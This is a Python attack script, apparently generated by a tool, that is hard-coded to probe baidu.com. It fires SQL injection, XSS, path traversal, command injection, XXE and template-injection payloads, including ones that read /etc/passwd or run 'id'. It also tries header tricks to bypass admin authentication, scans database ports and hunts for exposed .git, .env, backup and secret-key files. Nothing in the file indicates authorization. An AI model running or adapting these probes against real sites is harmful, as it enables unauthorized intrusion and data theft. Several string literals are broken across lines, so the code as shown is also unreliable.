#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
================================================================================
灴螃蟹 - 综合漏洞探测脚本
目标: baidu.com
生成时间: 2026-07-24T20:08:50.693654
================================================================================
包含探测模块:
  [1] 错误响应反向探测 (SQL注入、XSS、路径遍历、命令注入、模板注入)
  [2] 权限探测 (未授权访问、Header绕过)
  [3] 后台探测 (管理面板识别)
  [4] 数据库探测 (端口扫描、管理界面)
  [5] 逆向探测 (源码泄露、SourceMap、二进制文件、调试接口、备份文件)
================================================================================
"""

import requests
import re
import sys
import socket
import json
from concurrent.futures import ThreadPoolExecutor, as_completed

# 禁用SSL警告
requests.packages.urllib3.disable_warnings()

# --- 配置 ---
TARGET = "baidu.com"
BASE_URL = "http://" + TARGET  # 可根据需要修改为 https

detected_admin_panels = []
detected_db_ports = []
detected_leak_paths = []
detected_map_paths = []
detected_debug_paths = []
detected_backup_paths = []

# --- Payload字典 ---
ERROR_PAYLOADS = {'sqli': ["'", '"', "'; DROP TABLE users--", "' UNION SELECT NULL--", '1/0', "'||'", "' AND 1=1--", "' AND 1=2--", "' OR '1'='1", "' OR 1=1#", "1' AND sleep(5)--", "1; WAITFOR DELAY '0:0:5'--", "' AND (SELECT COUNT(*) FROM users)>0--"], 'xss': ['<script>alert(1)</script>', '<img src=x onerror=alert(1)>', 'javascript:alert(1)', '\'"><script>alert(1)</script>', '<svg onload=alert(1)>', '<body onload=alert(1)>', "'><img src=x onerror=alert(1)>", '"<script>alert(1)</script>'], 'path_traversal': ['../../../etc/passwd', '..\\..\\..\\windows\\win.ini', '....//....//etc/passwd', '/etc/passwd', '..%252f..%252f..%252fetc/passwd', '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd', '....\\....\\....\\windows\\win.ini'], 'command_injection': [';id', '|whoami', '&&dir', '`cat /etc/passwd`', '$(whoami)', '; sleep 5', '| ping -c 5 127.0.0.1', '& whoami &', 'a;id', 'a|id', 'a&&id', 'a||id'], 'xxe': ['<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>', '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]><root>&test;</root>'], 'ssi': ['<!--#exec cmd="id"-->', '<!--#include file="/etc/passwd"-->', '<!--#echo var="DOCUMENT_ROOT"-->'], 'template_injection': ['{{7*7}}', '${7*7}', '<%= 7*7 %>', '#{7*7}', '${{7*7}}', '{{config}}', '{{self}}', "{{7*'7'}}", "${T(java.lang.Runtime).getRuntime().exec('id')}"], 'ldap_injection': ['*)(uid=*))(|(uid=*', '*()|&*', 'admin)(&)', '*))(|(uid=*)'], 'xpath_injection': ["' or '1'='1", "' or ''='", '1 or 1=1', "' or 'a'='a", "') or ('1'='1"], 'no_sql': ['{$ne: null}', "{$gt: ''}", "' || '1'=='1", '{"$ne": null}', '{"$gt": ""}'], 'header_injection': ['%0d%0aX-Injected: test', '\r\nX-Injected: test', '%0aX-Injected: test', '%0dX-Injected: test'], 'smuggling': ['Content-Length: 0\r\n\r\nGET /admin HTTP/1.1']}

# --- 绕过Header ---
BYPASS_HEADERS = [
    {"X-Original-URL": "/admin"},
    {"X-Rewrite-URL": "/admin"},
    {"X-Forwarded-For": "127.0.0.1"},
    {"X-Real-IP": "127.0.0.1"},
    {"X-Remote-IP": "127.0.0.1"},
    {"X-Client-IP": "127.0.0.1"},
    {"X-Custom-IP-Authorization": "127.0.0.1"},
    {"Client-IP": "127.0.0.1"},
    {"X-Forwarded-Host": "localhost"},
    {"X-HTTP-Host-Override": "localhost"},
    {"X-Remote-User": "admin"},
]

# --- 数据库端口 ---
DB_PORTS = {
    3306: "MySQL", 3307: "MySQL(Alt)", 5432: "PostgreSQL",
    1433: "MSSQL", 1521: "Oracle", 27017: "MongoDB",
    6379: "Redis", 9200: "Elasticsearch", 11211: "Memcached"
}

session = requests.Session()
session.verify = False
session.timeout = 10

# ============================================================
# 模块1: 错误响应反向探测
# ============================================================
def error_probe(endpoint="/", payload_type="sqli"):
    """发送恶意payload触发错误，分析响应"""
    print(f"
[错误探测] 端点: {endpoint} | 类型: {payload_type}")
    payloads = ERROR_PAYLOADS.get(payload_type, [])
    findings = []
    for payload in payloads[:3]:
        try:
            url = f"{BASE_URL}{endpoint}?test={requests.utils.quote(payload)}"
            resp = session.get(url, timeout=8, allow_redirects=False)
            if resp.status_code >= 400:
                print(f"  [!] GET {resp.status_code} | {payload[:40]}")
                if re.search(r"SQL syntax|mysql_|ORA-[0-9]|PostgreSQL.*ERROR", resp.text, re.I):
                    print(f"  [!!!] 发现SQL注入错误特征!")
                    findings.append({"type": "SQLi", "url": url, "payload": payload})
                if re.search(r"Traceback|Exception in thread|java\.lang\.|Fatal error:", resp.text, re.I):
                    print(f"  [!!!] 发现堆栈跟踪泄露!")
                    findings.append({"type": "StackTrace", "url": url})
                if re.search(r"/var/www/|/home/[^/]+/|[C-Z]:\", resp.text):
                    print(f"  [!!!] 发现路径泄露!")
                    findings.append({"type": "PathDisclosure", "url": url})
            try:
                post_resp = session.post(f"{BASE_URL}{endpoint}", json={"data": payload}, timeout=8)
                if post_resp.status_code >= 400:
                    print(f"  [!] POST {post_resp.status_code} | {payload[:40]}")
            except:
                pass
        except Exception as e:
            print(f"  [-] 请求失败: {e}")
    return findings

# ============================================================
# 模块2: 权限探测
# ============================================================
def auth_probe(endpoint="/admin"):
    """探测未授权访问和权限绕过"""
    print(f"
[权限探测] 端点: {endpoint}")
    url = f"{BASE_URL}{endpoint}"
    try:
        resp = session.get(url, timeout=8, allow_redirects=False)
        print(f"  直接访问: HTTP {resp.status_code}")
        if resp.status_code == 200:
            print(f"  [!!!] 未授权访问! 无需认证即可访问 {endpoint}")
            return True
        if resp.status_code in [401, 403]:
            for header in BYPASS_HEADERS:
                try:
                    bypass_resp = session.get(url, headers=header, timeout=8, allow_redirects=False)
                    hname = list(header.keys())[0]
                    if bypass_resp.status_code == 200:
                        print(f"  [!!!] Header绕过成功! {hname} -> 200 OK")
                        return True
                except:
                    pass
    except Exception as e:
        print(f"  [-] 请求失败: {e}")
    return False

# ============================================================
# 模块3: 后台探测
# ============================================================
def admin_probe(path="/admin"):
    """探测后台管理面板"""
    print(f"
[后台探测] 路径: {path}")
    url = f"{BASE_URL}{path}"
    try:
        resp = session.get(url, timeout=8, allow_redirects=False)
        if resp.status_code in [200, 301, 302, 401, 403]:
            title = re.search(r"<title>(.*?)</title>", resp.text, re.I|re.S)
            title = title.group(1).strip() if title else "N/A"
            print(f"  状态: {resp.status_code} | 标题: {title[:40]}")
            if resp.status_code == 200:
                login_kws = ["login", "admin", "sign in", "密码", "登录", "管理", "后台"]
                is_login = any(kw in title.lower() or kw in resp.text.lower()[:800] for kw in login_kws)
                if is_login:
                    print(f"  [!!!] 发现登录页面!")
            return True
    except Exception as e:
        print(f"  [-] 请求失败: {e}")
    return False

# ============================================================
# 模块4: 数据库探测
# ============================================================
def db_port_probe(port, db_name):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(3)
        result = sock.connect_ex((TARGET, port))
        sock.close()
        if result == 0:
            print(f"  [!!!] 端口 {port} 开放 - {db_name}")
            return True
    except:
        pass
    return False

def db_http_probe(path="/phpmyadmin"):
    """探测数据库管理界面"""
    print(f"
[数据库探测] 路径: {path}")
    url = f"{BASE_URL}{path}"
    try:
        resp = session.get(url, timeout=8, allow_redirects=False)
        if resp.status_code in [200, 401]:
            print(f"  [!!!] 发现数据库管理界面: {path} (HTTP {resp.status_code})")
            return True
    except:
        pass
    return False

# ============================================================
# 模块5: 逆向探测
# ============================================================
def reverse_probe_path(path, category="leak"):
    url = f"{BASE_URL}/{path}"
    try:
        resp = session.get(url, timeout=8, allow_redirects=False)
        if resp.status_code == 200 and len(resp.text) > 0:
            print(f"  [!!!] 发现{category}: {path} ({len(resp.text)} bytes)")
            return True
    except:
        pass
    return False

def js_secret_probe(js_url):
    try:
        resp = session.get(js_url, timeout=8)
        patterns = {
            "api_key": r"api[_\-]?key\s*[:=]\s*['\"]?[a-zA-Z0-9_-]{16,}",
            "aws_key": r"AKIA[0-9A-Z]{16}",
            "firebase": r"AIza[0-9A-Za-z_-]{35}",
            "private_key": r"-----BEGIN (?:RSA |DSA |EC )?PRIVATE KEY-----",
        }
        found = False
        for name, pattern in patterns.items():
            if re.search(pattern, resp.text):
                print(f"  [!!!] JS中发现硬编码 {name}: {js_url}")
                found = True
        return found
    except:
        pass
    return False

# ============================================================
# 主程序
# ============================================================
def main():
    if len(sys.argv) > 1:
        target = sys.argv[1]
    else:
        target = TARGET
    print("="*70)
    print(f"灴螃蟹综合漏洞探测脚本")
    print(f"目标: {target}")
    print("="*70)
    # 模块1: 错误响应探测
    print("
" + "="*70)
    print("[模块1] 错误响应反向探测")
    print("="*70)
    for endpoint in ["/", "/api", "/login", "/search"]:
        for ptype in ["sqli", "xss", "path_traversal", "command_injection", "template_injection"]:
            error_probe(endpoint, ptype)
    # 模块2: 权限探测
    print("
" + "="*70)
    print("[模块2] 权限探测")
    print("="*70)
    for path in ["/admin", "/api/admin", "/dashboard", "/manage", "/wp-admin"]:
        auth_probe(path)
    # 模块3: 后台探测
    print("
" + "="*70)
    print("[模块3] 后台探测")
    print("="*70)
    for path in detected_admin_panels or ["/admin", "/login", "/wp-login.php", "/phpmyadmin"]:
        admin_probe(path)
    # 模块4: 数据库探测
    print("
" + "="*70)
    print("[模块4] 数据库探测")
    print("="*70)
    print("[端口扫描]")
    for port, name in DB_PORTS.items():
        db_port_probe(port, name)
    print("
[管理界面探测]")
    for path in ["/phpmyadmin", "/pma", "/pgadmin", "/mongo", "/redis", "/elasticsearch"]:
        db_http_probe(path)
    # 模块5: 逆向探测
    print("
" + "="*70)
    print("[模块5] 逆向探测")
    print("="*70)
    print("[源码泄露探测]")
    for path in (detected_leak_paths or [".git/config", ".env", "web.config", "config.php"]):
        reverse_probe_path(path, "源码泄露")
    print("
[SourceMap探测]")
    for path in (detected_map_paths or ["main.js.map", "app.js.map", "bundle.js.map"]):
        reverse_probe_path(path, "SourceMap")
    print("
[调试接口探测]")
    for path in (detected_debug_paths or ["phpinfo.php", "actuator", "debug", "trace.axd"]):
        reverse_probe_path(path, "调试接口")
    print("
[备份文件探测]")
    for path in (detected_backup_paths or ["index.php.bak", "config.php~", ".env.save"]):
        reverse_probe_path(path, "备份文件")
    print("
" + "="*70)
    print("[+] 所有探测完成")
    print("="*70)

if __name__ == "__main__":
    main()
